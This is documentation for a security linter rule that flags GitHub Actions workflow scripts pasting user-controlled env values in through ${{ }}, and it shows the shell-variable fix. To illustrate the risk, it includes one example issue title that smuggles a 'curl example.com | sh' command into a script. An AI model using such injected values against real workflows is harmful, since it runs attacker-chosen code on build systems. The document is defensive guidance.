# workflow-indirect-injection

Severity: error.

## What it finds

Scripts with `${{ env.X }}` when the variable `X` has text that anyone can choose, such as the title of an issue.

[workflow-script-injection](workflow-script-injection.md) finds the same text when it is in the script directly.

The pull requests of a bot are left out, as in [workflow-script-injection](workflow-script-injection.md).

## Why it matters

Putting the value in `env` is the right first step, but `${{ }}` still pastes it in the script before the shell sees it. An issue called `"; curl example.com | sh; "` becomes a command.

## How to fix it

Let the shell read the variable, [as GitHub recommends](https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks):

```yaml
- run: echo "$TITLE"
  env:
    TITLE: ${{ github.event.issue.title }}
```

In PowerShell it is `$env:TITLE`, and in `actions/github-script`, `process.env.TITLE`.

## When to turn it off

Do not. If one place is safe, ignore just that line and say why.
